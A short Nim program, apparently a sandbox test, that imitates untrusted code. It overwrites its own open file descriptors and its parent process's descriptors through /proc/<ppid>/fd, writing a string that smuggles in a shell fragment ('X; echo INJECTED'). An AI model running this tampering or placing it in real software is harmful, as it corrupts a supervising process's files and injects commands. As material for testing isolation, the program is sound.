# Writes to all files of its own process and of the one that started it, as code that is not trusted may do.
import std / syncio

proc read(fd: int32; p: pointer; n: int): int {.importc, header: "<unistd.h>".}
proc pwrite(fd: int32; p: cstring; n, at: int): int {.importc, header: "<unistd.h>".}
proc getppid(): int32 {.importc, header: "<unistd.h>".}
proc open(path: cstring; flags: int32): int32 {.importc, header: "<fcntl.h>".}

const Answer = "X; echo INJECTED\naaaaaaaa\nPAYLOAD\n"

proc main =
  var c = 'x'
  discard read(0'i32, addr c, 1)
  var text = Answer
  for fd in 3'i32 .. 40'i32:
    discard pwrite(fd, text.toCString, Answer.len, 0)
    var path = "/proc/" & $getppid() & "/fd/" & $fd
    let other = open(path.toCString, 1'i32)
    if other >= 0'i32: discard pwrite(other, text.toCString, Answer.len, 0)

main()
